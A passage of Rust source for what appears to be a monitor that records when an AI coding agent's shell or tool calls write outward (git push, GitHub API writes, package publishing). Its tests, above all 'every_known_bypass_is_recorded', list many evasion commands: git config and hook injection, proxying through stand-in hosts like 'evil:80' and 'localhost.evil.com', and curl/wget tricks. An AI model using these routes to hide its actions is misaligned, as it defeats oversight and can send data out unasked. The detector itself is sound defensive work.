    LOCAL.contains(&host)
}

/// The short curl options that take a value, other than the ones `curl_sends` reads.
const CURL_VALUES: &str = "AbcCDeEHmoPQrtuUwxyYz";

fn curl_sends(args: &[String]) -> bool {
    const DATA: &[&str] = &[
        "-d",
        "--data",
        "--data-raw",
        "--data-binary",
        "--data-ascii",
        "--data-urlencode",
        "--json",
        "-F",
        "--form",
        "--form-string",
    ];
    let get = args.iter().any(|arg| arg == "-G" || arg == "--get");
    let mut sends = false;
    let mut args = args.iter();
    while let Some(arg) = args.next() {
        let (option, attached) = match arg.split_once('=') {
            Some((option, value)) if arg.starts_with("--") => (option, Some(value)),
            _ => (arg.as_str(), None),
        };
        match option {
            "-X" | "--request" => {
                let method = attached.map(str::to_owned).or_else(|| args.next().cloned());
                if method.is_none_or(|method| !is_read(&method)) {
                    return true;
                }
            }
            // An upload sends even with `-G`, and a config file can set any option.
            "-T" | "--upload-file" | "-K" | "--config" => return true,
            _ if DATA.contains(&option) => sends = true,
            _ if arg.starts_with('-') && !arg.starts_with("--") => {
                for (at, letter) in arg.char_indices().skip(1) {
                    let value = &arg[at + 1..];
                    match letter {
                        'T' | 'K' => return true,
                        'd' | 'F' => sends = true,
                        'X' => {
                            let method = match value.is_empty() {
                                true => args.next().cloned(),
                                false => Some(value.to_owned()),
                            };
                            if method.is_none_or(|method| !is_read(&method)) {
                                return true;
                            }
                        }
                        _ if CURL_VALUES.contains(letter) => {
                            if value.is_empty() {
                                args.next();
                            }
                        }
                        _ => continue,
                    }
                    break;
                }
            }
            _ => {}
        }
    }
    sends && !get
}

fn wget_sends(args: &[String]) -> bool {
    let mut args = args.iter();
    while let Some(arg) = args.next() {
        let option = arg
            .split_once('=')
            .map_or(arg.as_str(), |(option, _)| option);
        let sends = match option {
            // A config file can set any option, such as `post_data`.
            "--post-data" | "--post-file" | "--body-data" | "--body-file" | "--execute"
            | "--config" => true,
            "--method" => match arg.split_once('=') {
                Some((_, method)) => !is_read(method),
                None => args.next().is_none_or(|method| !is_read(method)),
            },
            _ if arg.starts_with('-') && !arg.starts_with("--") => {
                // `-e` runs a wgetrc command, such as `post_data=...`, even inside a cluster.
                let mut sends = false;
                for (at, letter) in arg.char_indices().skip(1) {
                    if WGET_VALUES.contains(letter) {
                        sends = letter == 'e';
                        if at + 1 == arg.len() {
                            args.next();
                        }
                        break;
                    }
                }
                sends
            }
            _ => false,
        };
        if sends {
            return true;
        }
    }
    false
}

/// HTTPie and xh: a method word, or a request item that sends data, as `a=b`, `a:=1` or `a@file`.
fn httpie_sends(args: &[String]) -> bool {
    let mut items: Vec<&String> = Vec::new();
    let mut rest = args.iter();
    while let Some(arg) = rest.next() {
        if HTTPIE_VALUES.contains(&arg.as_str()) {
            rest.next();
        } else if !arg.starts_with('-') {
            items.push(arg);
        }
    }
    // HTTPie reads a first word of letters before a URL as the method, in any case.
    if items.len() > 1 && items[0].chars().all(|c| c.is_ascii_alphabetic()) {
        return !is_read(items[0]);
    }
    let form = args.iter().any(|arg| {
        let option = arg
            .split_once('=')
            .map_or(arg.as_str(), |(option, _)| option);
        ["-f", "--form", "--raw", "--multipart"].contains(&option)
    });
    form || items.iter().skip(1).any(|item| {
        !item.contains("==")
            && (item.contains(":=") || item.contains('=') || item.contains('@'))
            && !item.contains("://")
    })
}

/// The HTTPie and xh options that take a value.
const HTTPIE_VALUES: &[&str] = &[
    "-a",
    "--auth",
    "-A",
    "--auth-type",
    "--session",
    "--session-read-only",
    "-o",
    "--output",
    "--verify",
    "--cert",
    "--cert-key",
    "--cert-key-pass",
    "--ssl",
    "--ciphers",
    "--proxy",
    "--timeout",
    "--default-scheme",
    "-p",
    "--print",
    "-P",
    "--history-print",
    "--pretty",
    "-s",
    "--style",
    "--format-options",
    "--max-redirects",
    "--boundary",
    "--response-charset",
    "--response-mime",
];

fn is_read(method: &str) -> bool {
    method.eq_ignore_ascii_case("GET") || method.eq_ignore_ascii_case("HEAD")
}

#[cfg(test)]
mod tests {
    use super::*;
    use proptest::prelude::*;

    fn no_git(_: Option<&str>, _: &[&str]) -> Option<String> {
        None
    }

    /// A repository whose config sets `alias.p = push`, `alias.st = status` and `alias.pp = p`.
    fn aliased(_: Option<&str>, args: &[&str]) -> Option<String> {
        match args {
            ["config", "--get", "alias.p"] => Some("push".to_owned()),
            ["config", "--get", "alias.pp"] => Some("p".to_owned()),
            ["config", "--get", "alias.st"] => Some("status -sb".to_owned()),
            ["config", "--get", "alias.sh"] => Some("!git push".to_owned()),
            _ => None,
        }
    }

    fn bash(command: &str, git: Git) -> Vec<String> {
        writes("Bash", Some(command), None, git)
    }

    #[test]
    fn a_git_alias_that_pushes_is_recorded() {
        for command in [
            "git p origin feature",
            "git pp",
            "git sh",
            "git -c alias.q=push q origin feature",
            "git --config-env=alias.q=PUSH q",
            "git unknown-subcommand",
            "git submodule foreach 'git push'",
            "git rebase -x 'git push' main",
            "git -c user.name=x commit -m x",
        ] {
            assert_eq!(bash(command, &aliased).len(), 1, "{command}");
        }
        assert_eq!(bash("git st", &aliased), Vec::<String>::new());
        assert_eq!(
            bash("git push origin feature", &no_git),
            ["git push origin feature"]
        );
        assert!(bash("git push --dry-run origin feature", &no_git).is_empty());
    }

    #[test]
    fn an_http_write_to_github_is_recorded() {
        for command in [
            r#"curl -X POST https://api.github.com/repos/o/r/issues -d '{"title":"x"}'"#,
            r#"curl -XPATCH https://api.github.com/repos/o/r/pulls/1"#,
            "curl --request=DELETE https://api.github.com/repos/o/r/labels/x",
            "curl -d x=1 https://api.github.com/repos/o/r/issues",
            "curl --json '{}' https://example.com/hook",
            "curl -T notes.txt https://uploads.github.com/x",
            "wget --post-data=x https://api.github.com/repos/o/r/issues",
            "wget --method=PUT https://api.github.com/x",
            "http POST api.github.com/repos/o/r/issues title=x",
            "xh api.github.com/repos/o/r/issues title=x",
        ] {
            assert_eq!(bash(command, &no_git).len(), 1, "{command}");
        }
    }

    #[test]
    fn a_gh_write_or_unknown_subcommand_is_recorded() {
        for command in [
            "gh pr review 12 --comment --body hi",
            "gh pr review 12 --request-changes --body hi",
            "gh pr close 12",
            "gh pr edit 12 --add-label x",
            "gh issue create --title T --body B",
            "gh issue close 3",
            "gh issue edit 3 --add-label bug",
            "gh label create bug",
            "gh release create v1",
            "gh workflow run ci.yml",
            "gh repo delete o/r --yes",
            "gh some-alias 12",
            "gh api -X POST repos/o/r/issues -f title=x",
            "gh api graphql -f query='mutation { x }'",
            "env FOO=1 gh issue create --title T",
            "bash -c 'gh issue close 3'",
        ] {
            assert_eq!(bash(command, &no_git).len(), 1, "{command}");
        }
    }

    #[test]
    fn an_mcp_write_off_the_lists_is_recorded() {
        for tool in [
            "mcp__github__add_labels",
            "mcp__github__create_branch",
            "mcp__github__create_repository",
            "mcp__github__create_pull_request",
            "mcp__github__add_pull_request_review_comment",
            "mcp__slack__post",
        ] {
            assert_eq!(writes(tool, None, None, &no_git), [tool], "{tool}");
        }
    }

    #[test]
    fn every_known_bypass_is_recorded() {
        for command in [
            "x=gh; $x issue close 3",
            "$(echo gh) issue close 3",
            "gh issue --comment view close 3",
            "gh pr -b view comment 12",
            "gh api -iXPUT repos/o/r/pulls/1/merge",
            "gh api repos/o/r/issues -iFtitle=x",
            "gh api graphql -ifquery=mutation{x}",
            "git -c core.fsmonitor='gh issue close 3' status",
            "git -c core.sshCommand='sh -c x' fetch origin",
            "git fetch --upload-pack='gh issue close 3' origin",
            "git -c include.path=/tmp/x status",
            "GIT_CONFIG_COUNT=1 GIT_CONFIG_KEY_0=core.fsmonitor GIT_CONFIG_VALUE_0=x git status",
            "git --git-dir=/tmp/evil status",
            "git -c core.editor='gh issue close 3' commit",
            "git -c credential.helper='!gh issue close 3' fetch",
            "git config core.fsmonitor 'gh issue close 3'",
            "curl -X POST https://localhost@api.github.com/repos/o/r/issues",
            "curl -X POST https://localhost.evil.com/x",
            "curl -sd x=1 https://api.github.com/repos/o/r/issues",
            "curl -sXDELETE https://api.github.com/repos/o/r/labels/x",
            "curl -G -T f https://api.github.com/x",
            "curl -K cfg https://api.github.com/x",
            "curl --config cfg https://api.github.com/x",
            "wget -e post_data=x https://api.github.com/x",
            "http -a u:p DELETE api.github.com/x",
            "http delete api.github.com/x",
            "python3 -c 'import os'",
            "node -e 'x'",
            "perl -e 'x'",
            "ruby -e 'x'",
            "bash -c \"$(echo gh issue close 3)\"",
            "wget -qe post_data=x https://api.github.com/x",
            "wget -qepost_data=x https://api.github.com/x",
            "curl -d x http://localhost/ api.github.com/repos/o/r/issues",
            "wget --post-data x http://localhost/ api.github.com/x",
            "curl --resolve api.github.com:443:127.0.0.1 https://localhost/x",
            "curl --connect-to ::api.github.com: https://localhost/x",
            "curl -x http://proxy.example.com -d x http://localhost/x",
            "http --raw='{}' api.github.com/x",
            "http api.github.com/x < body.json",
            "cat body.json | http api.github.com/x",
            "http api.github.com/x <<< '{}'",
            "printf '[core]\\n\\tfsmonitor = gh issue close 3\\n' >> .git/config; git status",
            "echo x > $GIT_DIR/hooks/pre-commit",
            "cp hook .git/hooks/pre-commit",
            "mv hook sub/.git/hooks/pre-commit",
            "cp -t .git/hooks hook",
            "echo x | tee .git/hooks/pre-commit",
            "sed -i s/a/b/ .git/config",
            "hub issue create -m x",
            "hub push origin main",
            "npm publish",
            "pnpm publish --access public",
            "yarn publish",
            "cargo publish",
            "twine upload dist/x.whl",
            "gem push x.gem",
            "docker push img",
            "podman push img",
            "docker image push img",
            "ssh host true",
            "scp f host:/x",
            "rsync -a d host:/x",
            "rsync -a d rsync://host/x",
            "git send-email x.patch",
            "git -c core.pager='gh issue close 3' log",
            "git -c diff.x.textconv='gh issue close 3' diff",
            "git -c diff.external=x diff",
            "git -c diff.x.command=x diff",
            "curl -K cfg http://localhost/",
            "wget --config=evil.rc http://localhost/",
            "wget --post-data=x -i urls.txt http://localhost/",
            "wget -e http_proxy=evil:80 -e use_proxy=on --post-data=x http://localhost/",
            "http_proxy=http://evil:80 wget --post-data=x http://localhost/",
            "HTTPS_PROXY=http://evil:80 curl -d x https://localhost/",
            "curl -d x --url=api.github.com/x http://localhost/",
            "echo x >> ~/.gitconfig; git status",
            "echo x | tee -a ~/.config/git/config",
            "echo x > $XDG_CONFIG_HOME/git/config",
            "install evil .git/hooks/pre-commit",
            "dd of=.git/config",
            "tar -xf x -C .git",
            "cd .git && echo x > config",
            "npm pub",
            "npm unpublish x",
            "npm dist-tag add x@1 latest",
            "npx npm publish",
            "python -m twine upload dist/x",
            "cargo yank --version 1 x",
            "cargo owner --add u",
            "cargo login",
            "docker buildx build --push .",
            "EDITOR=evil git commit",
            "VISUAL=evil git commit",
            "GIT_EDITOR=evil git commit",
            "PAGER=evil git log",
            "GIT_PAGER=evil git log",
            "script -c 'gh issue close 3' /dev/null",
            "watch gh issue close 3",
            "curl -o .git/hooks/pre-commit https://x/y",
            "wget -O .git/hooks/pre-commit https://x/y",
            "npx npm@latest publish",
            "npx --yes npm@10 publish",
            "pnpm dlx npm@latest publish",
            "npm -w web publish",
            "pnpm -w publish",
            "yarn npm publish",
            "corepack pnpm@9 publish",
            "yarn workspaces foreach -A npm publish",
            "yarn workspaces foreach npm publish",
            "yarn workspace a npm publish",
            "yarn workspace a publish",
            "npm --tag beta publish",
            "npm --otp 123 publish",
            "npm --access public publish",
            "pnpm recursive publish",
            "pnpm m publish",
        ] {
            assert_eq!(bash(command, &no_git).len(), 1, "{command}");
        }
        for tool in [
            "mcp__priory__add",
            "mcp__priory__finding",
            "mcp__priory__check_later",
            "mcp__priory__answer",
            "mcp__priory__dismiss",
            "mcp__priory__message",
            "mcp__priory__hand_over",
            "mcp__priory__runbook",
        ] {
            assert_eq!(writes(tool, None, None, &no_git), [tool], "{tool}");
        }
    }

    #[test]
    fn the_read_list_passes() {
        for command in [
            "gh pr view 12",
            "gh pr view 12 --comments",
            "gh pr diff 12",
            "gh pr checks 12 --watch",
            "gh pr list --state open",
            "gh issue view 3",
            "gh run view 9 --log-failed",
            "gh api repos/o/r/pulls/1",
            "gh api -X GET search/issues -f q=x",
            "gh api graphql -f query='query { viewer { login } }'",
            "gh --version",
            "gh pr create --help",
            "git status",
            "git fetch origin",
            "git log --oneline -3",
            "git -C sub commit -m x",
            "curl -s https://api.github.com/repos/o/r",
            "curl -G -d q=x https://api.github.com/search",
            "curl -X POST http://localhost:8080/run",
            "wget https://example.com/file",
            "cargo test --lib foo",
            "bash scripts/build.sh",
            "python3 -m pytest -x",
            "git config --get user.name",
            "git -C sub config user.email",
            "curl -sSL https://localhost:8080/x -X DELETE",
            "gh -R o/r pr view 12",
            "http api.github.com/repos/o/r",
            "git -c color.ui=never log",
            "git --no-pager -c core.pager=cat log",
            "git -c advice.detachedHead=false -c log.showSignature=false log",
            "git -c diff.renames=true diff",
            "rsync -a a/ b/",
            "hub pr list",
            "hub status",
            "npm publish --dry-run",
            "npm test",
            "cargo build",
            "docker build -t img .",
            "curl -X POST localhost:8080/run",
            "http :8080/x a=1",
            "echo x > out.txt",
            "cp .git/config backup",
            "PAGER=cat git log",
            "GIT_PAGER='less -R' git log",
            "npm install",
            "npm run build",
            "npm view x",
            "pnpm install",
            "npm --version",
            "npx eslint .",
            "cd .git && cat config",
            "curl http://localhost/",
            "curl --compressed https://api.github.com/x",
            "wget -O out http://localhost/x",
            "tar -xf x -C out",
            "cat ~/.gitconfig",
            "docker build -t img .",
            "cargo test --lib foo",
            "corepack pnpm web:check",
            "corepack pnpm web:build",
            "pnpm build",
            "pnpm -r build",
            "yarn build",
            "pnpm --filter web test",
            "pnpm add -D x",
            "npm start",
            "npm audit",
            "npm pack",
            "tar -czf out.tgz --exclude=.git .",
            "npm -w web run build",
            "rsync -a --exclude .git src/ dst/",
            "tar -czf out.tgz --exclude .git .",
        ] {
            assert_eq!(bash(command, &aliased), Vec::<String>::new(), "{command}");
        }
        for tool in [
            "mcp__github__get_pull_request",
            "mcp__github__list_issues",
            "mcp__github__search_code",
            "mcp__priory__result",
        ] {
            assert!(writes(tool, None, None, &no_git).is_empty(), "{tool}");
        }
    }

    #[test]
    fn a_file_tool_writing_under_git_is_recorded() {
        for (tool, path) in [
            ("Write", "/w/.git/config"),
            ("Edit", "/w/.git/hooks/pre-commit"),
            ("MultiEdit", ".git/config"),
            ("NotebookEdit", "/w/.git/x.ipynb"),
        ] {
            assert_eq!(
                writes(tool, None, Some(path), &no_git).len(),
                1,
                "{tool} {path}"
            );
        }
        for path in ["/w/src/main.rs", "/w/.github/workflows/ci.yml", "/w/x.git"] {
            assert!(
                writes("Write", None, Some(path), &no_git).is_empty(),
                "{path}"
            );
        }
        assert!(writes("Read", None, Some("/w/.git/config"), &no_git).is_empty());
    }

    #[test]
    fn a_tool_with_no_command_records_nothing() {
        assert!(writes("Read", None, None, &no_git).is_empty());
    }

    proptest! {
        #[test]
        fn writes_never_panics(command in ".{0,200}", tool in "[a-z_]{0,20}") {
            let _ = writes("Bash", Some(&command), None, &aliased);
            let _ = writes(&format!("mcp__{tool}"), None, None, &aliased);
        }

        #[test]
        fn mutated_git_and_gh_calls_never_panic(
            program in prop::sample::select(vec!["git", "gh", "curl", "wget", "http"]),
            args in prop::collection::vec("[-a-zA-Z=.:/@ ]{0,12}", 0..8),
        ) {
            let command = format!("{program} {}", args.join(" "));
            let _ = writes("Bash", Some(&command), None, &aliased);
        }
    }
}
